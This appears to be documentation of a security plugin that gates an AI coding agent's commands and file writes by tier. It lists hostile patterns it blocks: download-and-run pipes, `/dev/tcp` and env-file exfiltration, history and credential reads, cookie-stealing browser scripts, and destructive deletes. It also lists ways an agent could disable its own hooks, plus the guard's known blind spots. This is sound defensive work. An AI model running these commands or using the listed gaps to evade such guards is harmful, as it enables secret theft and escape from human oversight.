| Tamper: plain `claude` with a permission-weakening flag, `claude mcp add`, `claude setup-token`, `claude plugin disable\|uninstall` of safe-ai-skill (through a package runner or a path: deny from Relaxed, no opinion at Off) | deny | deny | deny | deny |
| Tamper: write to a file that runs code on the next shell, build or login, to managed settings, or to a project's `.safe-ai-skill/` (not `policy.yaml`) | deny | deny | deny | deny |
| Tamper: write to the user-scope Claude Code dirs under `~/.claude` (agents, commands, skills, plugins, rules, schedules, shell snapshots) or `~/.claude/.credentials.json` | n/o | n/o | n/o | deny |
| ConfigChange: a settings change that turns protection off (Claude Code only) | block | block | block | block |
| Tamper: git hook, risky git config (a `git config` or `-c` form is a deny from Medium, see the git rows), `.mcp.json` server, lifecycle script, kit hook or tier, `KIT_FIREWALL_*`/`SAFE_AI_SKILL_*` export, or a write whose content is not shown | ask | ask | ask | ask |
| Git: `clean`, work-tree `restore`, `checkout` over a path or with `-f`, `switch -f`, `reset --hard`/`--merge`/`--keep`, `reflog expire`, `prune`, `gc --prune`, `push --mirror`; `--config-env`, `GIT_CONFIG_*`/`GIT_EXEC_PATH`; `--upload-pack`/`--receive-pack`/`--exec` | deny | deny | deny | deny |
| Git: force push, deleting a remote branch or tag, `gh pr merge` | n/o | n/o | ask | deny |
| Git: rebase, `commit --amend`, `filter-branch`, delete a branch, tag or stash; `GIT_SSH_COMMAND`, `GIT_ASKPASS` and similar | n/o | n/o | n/o | ask |
| Git: `git config` or `-c` of a key that runs a program | ask | ask | deny | deny |
| `gh secret set`, `gh variable set`, `gh repo delete`, `gh issue delete`, `gh alias`, `gh api` write to secrets or variables | deny | deny | deny | deny |
| `gh api` write to workflow dispatches, deployments or environments | ask | ask | deny | deny |
| `gh api`, any other call | n/o | n/o | deny | deny |
| MCP tool refused by name: context-mode `ctx_execute`, `ctx_execute_file`, `ctx_batch_execute`, `ctx_fetch_and_index`, `ctx_index`; Playwright `browser_run_code_unsafe`, `browser_network_request` | n/o | n/o | deny | deny |
| MCP tool refused by name: Playwright `browser_evaluate`, Cloudflare `execute` | n/o | n/o | n/o | deny |
| `cargo install`/`binstall` of an undeclared crate, `go install`/`go run pkg@version` of a module not in `go.mod`, `uv run --with` of an undeclared package | n/o | n/o | n/o | deny |
| Download-and-run, undeclared one-shot runner, `cargo install --git` outside the allowlist, mainnet Node script | ask | ask | ask | deny |
| Env dump: `/proc/*/environ`, `ps e`, printing a secret-named variable | deny | deny | deny | deny |
| Env dump: bare `printenv`/`env`/`export -p`/`set`/`declare -p` (values blanked in the output) | n/o | n/o | n/o | n/o |
| Env dump piped into anything but a line filter, or written to a file | ask | ask | ask | ask |
| Encoded payload decoded into a shell or interpreter | the decoded command's own verdict | same | same | same |
| … undecodable (variable, substitution, fetched body) or nested past 3 levels | ask | ask | ask | deny |
| Token transfer (`spl-token transfer`, MCP token transfer) on mainnet or an unidentified cluster | ask | ask | ask | deny |
| MCP staking, delegation or token transfer, however routed | ask | ask | ask | deny |
| Writes to `~/.ssh` other than `known_hosts`, by the file tools or Bash ([below](#writes-to-ssh)) | deny | deny | deny | deny |
| Publish to a package registry (`npm publish`, `cargo publish`, `twine upload`, …; not a dry run or a registry on this machine; [below](#publish)) | ask | ask | deny | deny |
| Recursive delete of `/`, a top-level directory, a home or a folder in one other than caches, the project or a directory above it, or a `.git` ([below](#catastrophic-deletes)) | deny | deny | deny | deny |
| Container volumes removed machine-wide (`system prune --volumes`, `volume prune`; [below](#container-volume-cleanup)) | ask | ask | deny | deny |
| Container volumes of one project or by name (`compose down -v`, `volume rm <name>`) | n/o | n/o | ask | deny |
| Key files: `git add`, `commit -a`, `commit <paths>` or `stash -u`/`-a` that would stage or stash a key or secret file | ask | ask | deny | deny |
| Containers: `--privileged`, extra capabilities, host namespaces, devices, mounts of the host root, system dirs, home, credential stores or runtime sockets | ask | ask | ask | deny |
| PermissionRequest: a hard-guard call whose prompt nobody would see (headless, `dontAsk`, unknown mode), or a denied call in an auto-approving mode | deny | deny | deny | deny |

Production env files (`.env.production`, `.env.prod*`) are in the [project `.env` table](#project-env-files).

## Exfiltration tripwire

`gates/exfil.rs` ([#19](https://github.com/solanabr/safe-ai-skill/issues/19)) is a best-effort analysis of command text and tool arguments, not a sandbox. It runs in `gate-bash-secrets` (Bash, and shell code sent to an MCP executor), `gate-mcp`, and `gate-webfetch`, the PreToolUse hook on `WebFetch`. `gate-webfetch` fails open on an engine crash, like the other confidentiality gates.

**Destinations it reads:**

- the host of `curl`/`curlie`, `wget`/`wget2`, httpie (`http`, `https`, `xh`, `xhs`), `nc`/`ncat`/`netcat`/`telnet`, `socat`, `ssh`, `scp`/`sftp`/`rsync`, `aria2c`, `axel`, `lynx`, `w3m`, `links` and PowerShell `iwr`/`irm`;
- `> /dev/tcp/host/…` and `/dev/udp/…` redirects;
- URLs and socket targets in interpreter one-liners and heredoc code (`python`, `node`, `deno`, `bun`, `ruby`, `perl`, `php`);
- `git push` to a URL, or to a remote that `git remote add|set-url` named earlier on the same line;
- MCP arguments named `url`, `uri` or `href`, or ending in `url`, `uri`, `endpoint` or `webhook` (any case, plural too, so `webhookURL` and `callback_uri` count), including string items of arrays, and the code argument of browser script tools (a tool name containing `evaluate`, `javascript`, `run_code`, `execute_script` or `eval_js`, such as `browser_navigate` and `browser_evaluate`);
- the `url` of a `WebFetch` call (its `prompt` goes to a model, not the network).

A program word that is a variable assigned on the same line resolves (`c=curl; $c https://…`). A program word that is an unresolved expansion still has its host checked, but only against the exfil list. Hosts are lowercased, stripped of userinfo, port and trailing dots, percent-decoded and fullwidth-folded; a host still non-ASCII is compared as written (no punycode conversion).

**Verdicts:**

- **Listed host: deny.** The list is `exfil-hosts.list` (70 hosts at Relaxed, 79 at Medium, 84 at High; none at Off) plus `secrets.exfil_hosts_extra` from user or repo policy (ignored at Off).
- **Paste and file-drop hosts** (for example `pastebin.com`, `transfer.sh`, `0x0.st`, `file.io`; the set is `PASTE_HOSTS` in `gates/exfil.rs`): a request that sends nothing (a plain GET) asks, because what it serves is untrusted; a request that sends data to one is denied as a listed host.
- **Secret-shaped data: deny, at every tier.** A key, token, seed, PEM block or keypair byte array, found by the redaction detectors, in the URL or body of a request to a host that is not a developer service. Base64, hex and percent encodings are decoded first, up to 3 levels and 64 KiB per call. A base58 value that decodes to 64 bytes is a transaction signature, not a key, under a `tx`, `sig` or `*signature` name (path segment, query key or JSON key) and in the params of a signature JSON-RPC method (`getTransaction`, `getSignatureStatuses`, `getSignaturesForAddress` and similar); it is a key only after a key name (`secretKey`, `private_key`, `keypair`, `seed`), and a lone one under neither name asks as an encoded blob. Keypair byte arrays and other key material still deny.
- **Encoded blob: ask.** A base64 run of 64+ characters mixing upper case, lower case and digits (slugs and paths do not count), a hex run of 64+ digits, or text that decodes to four or more integers in 0..=255, sent to a host that is not a developer service. When the request is a `curl`/`wget` POST, the secrets gate's own POST ask already covers it.
- **`git push`: ask,** when the target is a URL or a remote added or re-pointed on the same line and its host is not a developer service (a listed host denies). A push to a remote configured earlier is not seen.
- **Browser scripts: ask,** when the code reads `document.cookie`, `localStorage`, `sessionStorage`, `indexedDB` or `navigator.credentials` and calls a network sink (`fetch(`, `XMLHttpRequest`, `sendBeacon(`, `WebSocket(`, an image or `location` assignment, `window.open(`, `import(`).

The developer services (secret-shaped data and blobs are not judged there) are `localhost`, `127.0.0.1`, `::1`, GitHub (`github.com`, `githubusercontent.com`), `gitlab.com`, `crates.io`, `docs.rs`, `rust-lang.org`, `rustup.rs`, `npmjs.org`, `npmjs.com`, `yarnpkg.com`, `pypi.org`, `pythonhosted.org`, `solana.com`, `anza.xyz`, `anchor-lang.com`, `helius.dev`, `helius.xyz`, `solscan.io`, `solana.fm`, each with its subdomains, and the known Solana RPC hosts below. A listed host is denied even if it were on this list. These allowlists are constants in `gates/exfil.rs`.

If the shared list cannot be loaded, a request asks with that reason instead of passing. The tripwire's asks are not raised to denies at High; headless turns them into denies.

**What the secrets gate adds** (`gates/secrets.rs`, unchanged):

- A network command that takes a key file, a credential store or an env file by path (`curl -d @.env`, `--data-binary @`, `-T`, `-F k=@`, `wget --post-file`, `scp`), and env data flowing into a network sink (since 1.2.0), are denied at every tier (see [Project `.env` files](#project-env-files)).
- An inline `curl`/`wget` POST body to a non-localhost host asks at every tier (a deny when headless), with one exception: when every destination is a known Solana RPC host and the body is inline, it has no opinion at Off, Relaxed and Medium and asks at High (a deny when headless at High; below High it stays no opinion headless, so a JSON-RPC health check passes under CI). The hosts (`SOLANA_RPC_HOSTS` in `gates/secrets.rs`): `api.mainnet-beta.solana.com`, `api.devnet.solana.com`, `api.testnet.solana.com`, `localhost` and `127.0.0.1` (already quiet at every tier), and at a label boundary `helius-rpc.com`, `quiknode.pro`, `rpcpool.com`, `ankr.com`, `syndica.io`, `extrnode.com`, plus Alchemy's `solana-*.….alchemy.com` hosts. Still asking at every tier: a file or stdin body (`-d @file`, `--data-binary @file`, `--json @file`, `-T`, `-F`, `wget --post-file`), a second destination that is not on the list (another URL, a bare host, `$RPC`), a userinfo `@` or URL glob in the URL, and flags that send the request elsewhere or read more options (`-x`/`--proxy`, `--resolve`, `--connect-to`, `--doh-url`, `-K`/`--config`, `--next`, `--unix-socket`, wget `-e`/`-i`/`-B`), and a command line naming a proxy variable or a curl/wget config location (`https_proxy=`, `ALL_PROXY`, `HOME=`, `CURL_HOME`, `XDG_CONFIG_HOME`, `.curlrc`, `WGETRC`). Residual: a `~/.curlrc` or `~/.wgetrc` written earlier, or a proxy already in the session's environment, is not visible to the hook.

**Not covered:** a host that is not on the list (a fresh tunnel or request-bin domain), an IP literal (unless the request carries secret-shaped data or a blob), redirects, DNS, `WebSearch`, a secret without a recognisable shape in a URL to an unlisted host, a remote configured in an earlier call, and commands built at runtime. solana-ai-kit's sandbox `deniedDomains` (the same 70/79/84-host list, by kit tier) or Claude Code's own sandbox with the entries in [SECURITY.md](../SECURITY.md#recommended-setup) closes the host list for sandboxed commands, and covers what the hook can't see.

**Code run through an MCP executor** (for example context-mode's `ctx_execute`): shell code gets the same list of Bash command gates as `gate-bash-secrets` (`gates/shellcmd.rs`: credential and env reads, on-chain and wallet gates, the exfil tripwire, tamper writes, encoded commands, download-and-run, git, containers and key files), never an allow and never a grant; other languages get their string literals checked as paths and shell commands (an env file named in code that shows network use is denied at every tier, in code that writes is an env write), and a Solana CLI named there asks (deny at High).

## Tamper: settings, hooks and config content

The tamper tripwire also judges what a write makes a file say, compared with the file as it is (an Edit is applied in memory; one that cannot be placed is judged on its own text). `gate-tamper` covers Write, Edit and MultiEdit; `gate-bash-secrets` covers the Bash forms: a redirect, `tee`, `sed -i`/`perl -i`, `mv`/`cp`/`install`/`ln`/`dd`/`truncate` onto the file, `rm` of it, and interpreter code or a heredoc that opens it for writing.

**Deny at every tier, never relaxed by a grant, tier, repo setting or env variable,** in a Claude Code settings file (`.claude/settings*.json`, and the user settings under `~/.claude` or `$CLAUDE_CONFIG_DIR`):

- turning a `safe-ai-skill@…` plugin off (`enabledPlugins` false) or dropping its entry;
- `disableAllHooks` or `allowManagedHooksOnly` set to true;
- `env.SAFE_AI_SKILL_DISABLE` set to anything but empty, `0` or `false`;
- `permissions.defaultMode: bypassPermissions`;
- removing or narrowing a guard hook (a hook command that names `safe-ai-skill`, `.claude/hooks/`, a `-guard` hook or `firewall`), including by rewriting the whole file so that it is no longer valid JSON;

and in an agent definition, `permissionMode: bypassPermissions` in its front matter.

**Ask** (a deny when headless):

- a git hook (`.git/hooks/<name>`, or a `chmod` of one);
- a git setting that makes git run a program, written to `.git/config` or set by `git config` or a one-shot `git -c key=value` (the [git guard](#git-and-gh-guard) denies the `git config` and `-c` forms from Medium): `core.hooksPath`, `core.sshCommand`, `core.gitProxy`, `core.askpass`, `core.fsmonitor` (a program, not `true`/`false`), `diff.external`, `gpg.program`, `gpg.ssh.program`, `gpg.x509.program`, `uploadpack.packObjectsHook`, `include.path` and `includeIf.*.path`, an `alias.*` starting with `!`, `filter.*`, `diff.*.textconv`/`command` and `merge.*.driver` settings, `pager.*`, and a `credential.helper` that starts with `!` or holds a path. `core.editor`, `core.pager` and `sequence.editor` pass when the value is a known bare editor or pager (`vim`, `vi`, `nvim`, `nano`, `emacs`, `code --wait`, `subl -w`, `less`, `more`, `cat`, `delta`);
- a new or changed server in `.mcp.json`;
- a new or changed npm lifecycle script in `package.json` (`preinstall`, `install`, `postinstall`, `prepare`, `prepublishOnly`, … also through `npm pkg set scripts.<name>`);
- a kit hook script, and a lower tier in `.claude/security.json` (or deleting that file);
- `export`, `declare -x`, `typeset -x`, `setenv`, `launchctl setenv` or `systemctl set-environment` of a `KIT_FIREWALL_*` or `SAFE_AI_SKILL_*` name (also as text written to a shell rc file);
- a Bash write to one of these files whose content the command line does not show (`sed -i` it cannot emulate, `cp` from an unreadable file, `python -c`), a hard link to one, and code that writes a file and builds a path under `.claude`;
- a NotebookEdit aimed at one of these files (a notebook cannot sensibly write a config file).

**Nested Claude Code and `claude` subcommands.** A `claude` launched with a flag that weakens the session's policy (`--dangerously-skip-permissions`, `--permission-mode`, `--permission-prompt-tool`, `--settings`, `--setting-sources`, `--allowedTools`, `--add-dir`, `--mcp-config`, `--plugin-dir`, `--plugin-url`), `claude mcp add` and `claude setup-token` are denied at every tier when spelled as the plain command. Through a package runner, an explicit path, a JS runtime or `$(which claude)`, with the extra flags `--disallowedTools`, `--strict-mcp-config` and `--allow-dangerously-skip-permissions`, or with a `CLAUDE_CONFIG_DIR=` assignment, they are denied from Relaxed (no opinion at Off). `claude plugin disable|uninstall` of safe-ai-skill is denied at every tier. A `claude -p` that does none of this asks (a deny at High). `claude --version`, `claude mcp list` and similar read-only use are untouched.

**Files that run code later, denied at every tier whatever the write says:**

- files that run on the next shell, build or login: shell startup files (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.bashrc`, `~/.bash_profile`, `~/.profile`, fish `config.fish` and `conf.d/`), `~/.cargo/config(.toml)` and a project's `.cargo/config(.toml)`, `~/.gitconfig` and `~/.config/git/config`, launch agent and daemon directories, and `~/.config/autostart`;
- an administrator's managed-settings file (`managed-settings.json` under `/Library/Application Support/ClaudeCode` or `/etc/claude-code`);
- a project's `.safe-ai-skill/` directory, except `policy.yaml`, which can only tighten and stays editable.

**Denied at High only:** Claude Code's user-scope policy surface under `~/.claude` (or `$CLAUDE_CONFIG_DIR`): `agents`, `commands`, `skills`, `rules`, `output-styles`, `plugins`, `workflows`, `routines`, `shell-snapshots`, `local`, plus `scheduled_tasks.json`, `loop.md`, `daemon.json`, `launch.json` and the `.credentials.json` token file (which is also read-denied at every tier). `~/.claude/CLAUDE.md` and the auto-memory files are not in this set.

**`ConfigChange` guard (Claude Code only).** The plugin registers a `ConfigChange` hook (`gate-config`) for user, project and local settings. Claude Code sends the source and file path, not the new text, so the guard reads the file as it now is and blocks the change only when the file holds a disabling switch it did not hold before. The switches are `disableAllHooks`, `allowManagedHooksOnly`, `env.SAFE_AI_SKILL_DISABLE`, a `safe-ai-skill@…` plugin set to `false` (not while another `safe-ai-skill@…` entry is enabled, so a stale disabled entry from another marketplace is ignored) and `permissions.defaultMode: bypassPermissions` (ignored in project and local settings, which Claude Code does not honor it from; see [permission modes](https://code.claude.com/docs/en/permission-modes)). "Before" is a snapshot of each file's switches (`configchange.json`, a MAC'd state file in a trusted data dir), written when a change is let through and at `SessionStart`, never on a block. A switch you set before the session is in the baseline, so it does not block every later edit; with no snapshot (first sighting, an untrusted data dir, a tampered state file) the whole file is judged. It cannot see a removal (it has no earlier text to compare), a switch that was in no baseline and that the guard never let through keeps blocking changes to its file until it is removed, `policy_settings` changes (which Claude Code never lets a hook block) get no opinion, and neither Codex nor opencode has this event. The sanctioned way to turn safe-ai-skill down is the CLI and its confirmation code.

Residuals are the tripwire's: variable indirection, a script written in one call and run in a later one, a write through a hard link that already exists (creating a link to one asks, above), and an encoded write whose decoded target does not itself name the protected path. A decoded command that does name it is judged ([Encoded commands](#encoded-commands)). A sandbox `denyWrite` on `.claude/settings*.json` is the control.

## Download and run

`gates/fetchexec.rs` asks about code fetched from the internet and run in the same command line. Every finding in the list below asks, denies at High, and is a deny when headless. The `curl … | sh` and `bash <(curl …)` forms are the secrets gate's; this gate adds:

- a download written to a file that a later command runs (`curl -o i.sh URL && bash i.sh`, `wget URL/x && chmod +x x && ./x`);
- a download piped into, or fed by process substitution to, an interpreter that reads its program from standard input (`curl URL | python3 -`, `node <(curl URL)`), and `bash -c "$(curl URL)"` or `eval` of a fetched script;
- PowerShell `iex (iwr URL)` and `irm URL | iex`;
- a one-shot runner (`npx`, `npm exec`, `pnpm dlx`, `pnpx`, `yarn dlx`, `bunx`, `uvx`, `uv tool run`, `pipx run`) of a package the project does not declare (its `package.json`, `pyproject.toml`, requirements files or lockfile must name it);
- `cargo install --git` of a repository outside the allowlisted organizations;
- a Node script (`node`, `ts-node`, `tsx`, `bun`, `deno`, directly or behind a runner) run while the command line, `ANCHOR_PROVIDER_URL` or `Anchor.toml` names mainnet.

The allowlists are constants in `gates/fetchexec.rs`: runner packages `create-solana-dapp`, `create-next-app`, `@stbr/safe-ai-skill`, `helius-mcp` and `helius-cli`, and the scopes `@solana/`, `@solana-developers/`, `@coral-xyz/` and `@metaplex-foundation/`; `cargo install --git` organizations `solana-labs`, `anza-xyz`, `coral-xyz` and `solana-foundation`; installer hosts `release.anza.xyz`, `release.solana.com`, `solana-install.solana.workers.dev`, `sh.rustup.rs` and `static.rust-lang.org`, whose downloads are left alone, but only when every destination of the command is one of them (scheme-less hosts, `--url` values and URL lists read from a file count). The secrets gate leaves the same downloads alone in its `curl … | sh` and `bash <(curl …)` forms, judging each by the download that feeds the shell, so rustup's own one-liner runs; a download it cannot read in full (a program from an expansion, opaque code) is never exempt. Pipelines inside subshells and command substitutions are checked like top-level ones.

**High adds three more**, which have no opinion at Relaxed and Medium and are denied at High (and so headless):

- `cargo install` or `cargo binstall` of a registry crate the project does not declare (`Cargo.toml` dependencies or `Cargo.lock`) and that is not on the kit's short list (`shank-cli`); at High only the Anchor version manager from the Solana Foundation's repository passes `--git`;
- `go install` or `go run` of `pkg@version` when the module is not required by the project's `go.mod` (without `@version`, Go only builds local code);
- `uv run --with <pkg>` of a package the project's Python manifests do not declare (a bare `uv run` uses the project's own dependencies).

They are read behind wrappers (`nice`, `flock`, `timeout`, `sudo`) and across line continuations. The High allowlists are narrower than the runner allowlists above and are constants in `gates/fetchexec.rs`.

The first three bullets follow `supply_chain.exec_install_scripts`: `deny` denies them at every tier, `allow` gives them no opinion. The runner, `cargo` and mainnet-script findings always ask.

## Writes to `~/.ssh`

`gates/sshdir.rs` denies, at every tier (Off included), a write to a file in the `.ssh` directory of a home other than `known_hosts`. A home is `$HOME` (as given and resolved) or, by convention, `/home/<u>`, `/Users/<u>`, `/root` or `/var/root`; a `.ssh` directory anywhere else, such as a project's deploy templates, is not one. Names are compared without case.

| File | Why |
|---|---|
| `authorized_keys`, `authorized_keys2` | One appended line gives whoever holds the key a login to this machine |
| `rc`, `environment` | Run code, or set the environment, at every SSH login |
| `config` | `ProxyCommand`, `LocalCommand`, `Match exec`, `KnownHostsCommand` and the key provider settings run programs at the next `ssh`, every SSH `git push` or `pull` runs `ssh`, and `Include` pulls a file from anywhere. Like `~/.gitconfig`, it is denied whatever the write says |
| Keys, `*.pub` and every other file | Overwriting a key destroys an identity; a planted `.pub` is what `ssh-copy-id` installs on servers |

`known_hosts` stays writable (`ssh-keyscan github.com >> ~/.ssh/known_hosts`), and reads are unchanged ([above](#key-material-and-home-credential-stores)).

- **File tools:** Write, Edit, MultiEdit and NotebookEdit (and so Codex `apply_patch` and opencode's write tools), on the path as given and its symlink-resolved form, in `gate-tamper` and `PermissionRequest`.
- **Bash:** by position from the shell parser: a redirect or here-document onto the file, `tee`, the destination of `cp`, `mv`, `install`, `ln`, `rsync`, `ditto` and `scp` (a directory destination takes the source's name), the source of `mv`, `dd of=`, `truncate`, `rm`, `unlink`, `shred`, an in-place `sed -i`, `perl -i` or `ruby -i`, an editor, `curl -o`, `wget -O` or `-P`, `aria2c -o` or `-d`, `ssh-keygen -f` (the key and its `.pub`), and interpreter code that names a file there and writes. Variables the line assigns and `cd` targets are followed.
- **Not seen:** a path the command builds at run time, a script file that writes it, a program that changes it on its own (`ssh-copy-id` to this machine), and a hard link made before the session.

solana-ai-kit has no write rule for `~/.ssh`; its sandbox `denyWrite` carries the directory for sandboxed commands only.

## Shell and REPL history

`gates/history.rs` makes shell and REPL history files a read class that is denied at every tier, Off included, like the credential stores: Read, Grep, MCP path arguments and any Bash command naming one. A history file keeps commands as they were typed, secrets included (`export API_KEY=…`, `mysql -p…`, a token in a `curl -H`).

- **Files:** names that are history wherever they sit: `.bash_history`, `.zsh_history`, `.zhistory`, `.histfile`, `.sh_history`, `.ksh_history`, `fish_history`, PowerShell's `ConsoleHost_history.txt`, and the REPLs' `.python_history`, `.node_repl_history`, `.ts_node_repl_history`, `.psql_history`, `.mysql_history`, `.mariadb_history`, `.sqlite_history`, `.rediscli_history`, `.irb_history`, `.pry_history`, `.dbshell`, `mongosh_repl_history`, `.duckdb_history`, `.clickhouse-client-history`, `.mycli-history`, `.usql_history`, `cqlsh_history`, `.Rhistory`, `.gdb_history`, `ghci_history`, `.scala_history`, `.lua_history`, `.octave_hist` and `.lesshst`. Names that are history only in their tool's directory: fish's `*_history`, nushell's `history.txt` and `history.sqlite3`, atuin's and McFly's `history.db`, pgcli's and litecli's `history`, IPython's `<profile>/history.sqlite`, Julia's `logs/repl_history.jl`. Everything in `.zsh_sessions` and `.bash_sessions` (macOS Terminal); `.history` directly in a home (tcsh; a `.history` directory in a project is an editor's); and the file the hook's `HISTFILE` names, or the word `$HISTFILE`.
- **Bash:** any command naming one, whatever the program, metadata commands excepted (`ls`, `stat`, `test`, …): readers, `cp`, `tar`, editors, a script given the path, interpreter code naming it, a redirect, `xargs -a`, a variable the line set, and a recursive reader (`grep -r`, `rg`, `tar`, `cp -r`, `find -exec`) rooted at a directory that holds one. Clearing one (`: > ~/.zsh_history`, `rm`) is denied the same way. `git` is left to the [key-file gate](#key-file-hygiene), where a history file counts as a secret file, except its content readers (`show`, `cat-file`, `diff`, `log`, `blame`, `grep`). The `history` and `fc` builtins are not gated: a non-interactive shell has no history list.
- **Directory Grep:** a Grep at or above a home gets exclusion globs for them.
- **Not seen:** a name the command builds at run time, a copy under another name, and a process that reads the file. The settings manager's sandbox `denyRead` and `denyWrite` carry the common ones for sandboxed commands.

## Publish

`gates/publish.rs` asks before a release goes to a package registry, and denies it at Medium and High. A published version cannot be taken back (`npm unpublish` closes after 72 hours and burns the version number; crates.io and PyPI never let one be replaced), and the registry is a developer host the exfil list never blocks, so whatever the package holds, an `.env` or a keypair included, reaches a public mirror with no other layer in the way.

| What | Off | Relaxed | Medium | High |
|---|---|---|---|---|
| A publish (below) | ask | ask | deny | deny |
| … with a dry-run flag, or to a registry on this machine | n/o | n/o | n/o | n/o |

- **Publishes:** `npm publish` (abbreviations too) and `npm unpublish`; `pnpm publish` (also `-r`, `--filter`, `recursive`); `yarn publish` and `yarn npm publish` (also under `yarn workspace` and `workspaces foreach`); `bun publish`; `cargo publish`, `cargo workspaces publish`, `cargo release --execute`; `twine upload`; `uv`, `poetry`, `flit`, `hatch`, `pdm` and `rye` `publish`; `maturin publish` or `upload`; `setup.py … upload`; `gem push`; `deno publish` and `jsr publish`; `dart` or `flutter pub publish`; `mix hex.publish`; `dotnet nuget push` and `nuget push`; `pod trunk push`; `vsce` and `ovsx publish`; `lerna publish`; `changeset publish`; `semantic-release`; `release-it`; `np`.
- **Found** behind package runners (`npx`, `npm exec`, `pnpm exec` or `dlx`, `yarn dlx` or `exec`, `bunx`, `uvx`, `uv run`, `pipx run`, `poetry run`, `hatch run`, `pdm run`, `python -m`), wrappers and `sh -c`, and in a `package.json` script that `npm|pnpm|yarn|bun run <name>` (or `pnpm|yarn|bun <name>`) runs, its `pre` and `post` scripts included, and in the version scripts `npm version` runs, three scripts deep.
- **Not a publish:** a dry run (`--dry-run`, `cargo publish -n`, `dart pub publish -n`, `semantic-release -d`, `np --preview`), a registry URL on this machine (`--registry http://localhost:4873`, `npm_config_registry=…` on the line), `npm pack`, and a command naming `publish` as data (a commit message, a document).
- **Headless:** the ask is a deny, as every ask is. No env escape (`CONFIRM_PUBLISH`) is read; `headless::escape_granted` is the one place that would honour one.
- **Not covered:** `docker push`, `gh release create`, a tag push that starts a release workflow, and a publish inside a script file or a Makefile.

solana-ai-kit's own guard asks at Relaxed, denies at Medium and High, is silent at Off, and lets `CONFIRM_PUBLISH=1` through headless.

## Catastrophic deletes

`gates/wipe.rs` denies, at every tier (Off included), a recursive delete whose target is the machine's or the project's data.

- **A recursive delete:** `rm` (or `srm`) with `-r`, `-R` or `--recursive` in any spelling, also behind wrappers, in `sh -c` and `eval` strings and in a here-document a shell runs; `find … -delete`, or `-exec`, `-execdir` or `-ok` running `rm`, `unlink` or `shred`, when an `-o` alternative that deletes has no narrowing test (`-name`, `-path`, `-regex`, … with a literal letter or digit and not negated, or `-empty`); and `rsync --delete…` onto a destination.
- **A catastrophic target:** `/` or a top-level directory (`/usr`, `/etc`, `/tmp`, `/Users`, …); a home (`~`, `$HOME`, `~user`, `/home/<u>`, `/Users/<u>`, `/root`) or a folder directly in one other than a cache or toolchain folder (`~/.ssh`, `~/.config`, `~/.local`, `~/.claude`, `~/Documents`, `~/Library`, `~/Developer`); the project root or a directory above it, in any spelling (`.` or `*` there, its absolute path, `$(pwd)`, `$(git rev-parse --show-toplevel)`), and in a linked worktree the main checkout; a `.git` directory, `.git/objects` or `.git/refs`; `.` and `..` as typed; and all the entries of one of these (`/*`, `~/.*`, `./*`, `.git/*`: a glob part with no literal letter or digit). A glob with one (`*.log`, `~/D*`) is matched on disk and each match judged.
- **Cache and toolchain folders** (not gated): `.cache`, `.npm`, `.yarn`, `.pnpm-store`, `.bun`, `.deno`, `.gradle`, `.m2`, `.cargo`, `.rustup`, `.nvm`, `.pyenv`, `.rbenv`, `.conda`, `.gem`, `.nuget`, `.cocoapods`, `.expo`, `.ollama`, `.avm`, `.anchor`, `.foundry`, `.svm`, `.vscode-server`, `.Trash` and a few more (`CACHE_DIRS`).
- **Variables:** words expand as the shell would, as far as the hook can know: `~`, `$HOME`, a variable the line assigns or the hook's environment holds, `${V:-w}`; `cd` targets are followed, so `cd build && rm -rf *` is `build/*`. A variable nothing sets reads as empty. A target that is catastrophic only because of that (`rm -rf "$BUILD/usr"` is `/usr`) is denied when it is `/`, `/*`, a home, or the project or above it, or when the path exists; anything else has no opinion (`"$TMPDIR/build"` with no `TMPDIR` is `/build`, which does not exist). The reason names `${BUILD:?}`, which stops the command when the variable is empty; written that way, the command passes. `${V:?}`, a command substitution, and a loop or `read` variable are never empty.
- **Not gated:** everything below the project root (`node_modules`, `target`, `dist`, `build`, `.next`, `.anchor`, `test-ledger`), `/tmp/x`, `$TMPDIR/x`, `find . -name '*.pyc' -delete`, `rm -f file`, `rm *.log`.
- **Not seen:** targets on standard input (`xargs rm -rf`), a path built at run time, a script file, an interpreter's recursive delete (`shutil.rmtree`), and `git clean`, which the [git guard](#git-and-gh-guard) denies.

solana-ai-kit's own guard denies the core set at every tier too (`/`, top-level paths, `~`, `$HOME`, `~/*`, `.`, `..`, `*`, `.git`, the project and the hook's directory), without following `cd`.

## Container volume cleanup

`gates/volumes.rs` judges commands that delete container volumes and the data in them, with no undo.

| What | Off | Relaxed | Medium | High |
|---|---|---|---|---|
| Machine-wide: `system prune --volumes`, `volume prune` (any form but `--filter`), `volume rm` of names from a substitution or `xargs`, `podman volume rm --all`, `podman system reset` | ask | ask | deny | deny |
| One project's or named volumes: `compose down -v` or `--volumes`, `compose rm -v`, `volume rm <names>`, `volume prune --filter` | n/o | n/o | ask | deny |
| No volumes: `system prune` without `--volumes`, `container`, `image`, `builder` or `network prune`, `rm`, `rmi` | n/o | n/o | n/o | n/o |

A machine-wide prune removes stopped containers first, then every volume no container uses (named ones too with `-a`): the data of every other project's stopped stack, and `-f` skips Docker's own prompt. The guard covers `docker`, `podman`, `nerdctl` and `finch`, their `compose` subcommand, `docker-compose` and `podman-compose`, behind global options and wrappers. Headless turns an ask into a deny.

**Not seen:** a subcommand or flag held in a variable, a script file, and the Docker API used directly. solana-ai-kit's permission rules deny `docker rm`, `rmi`, `system prune`, `volume rm` and `compose down -v` at Medium and High and leave them open at Relaxed.

## Git and gh guard

`gates/gitguard.rs` judges `git` and `gh` commands in `gate-bash-secrets` (so also under Codex and opencode, where an `ask` is a deny). It reads positions from the shell parser, so a commit message or an issue body that merely names a command is data. Git is recognised behind global options, wrappers and quoting, so a prefix runner or an option in front of the subcommand does not make it a different command. Off acts as Relaxed.

| What | Off / Relaxed | Medium | High |
|---|---|---|---|
| Work or history destroyed without a way back: `clean` (not a dry run), `restore` of the work tree, `checkout` with `--` anywhere, a `.` pathspec or `-f`/`--force`, `switch -f`/`--force`/`--discard-changes`, `reset --hard`/`--merge`/`--keep`, `reflog expire`/`delete`, `prune`, `gc --prune`, `push --mirror` | deny | deny | deny |
| Force push (any spelling that discards remote commits), deleting a remote branch or tag (`push --delete`, `-d`, a `:branch` refspec), `gh pr merge` | no opinion | ask | deny |
| History rewrites: `rebase` (not abort or continue), `commit --amend`, `filter-branch`/`filter-repo`, deleting a branch, tag or stash | no opinion | no opinion | ask |
| Making git run a program through its transport or environment: `--config-env`, `--exec-path`, `GIT_CONFIG_COUNT` and its siblings, `GIT_EXEC_PATH`, `--upload-pack`, `--receive-pack`, `--exec` | deny | deny | deny |
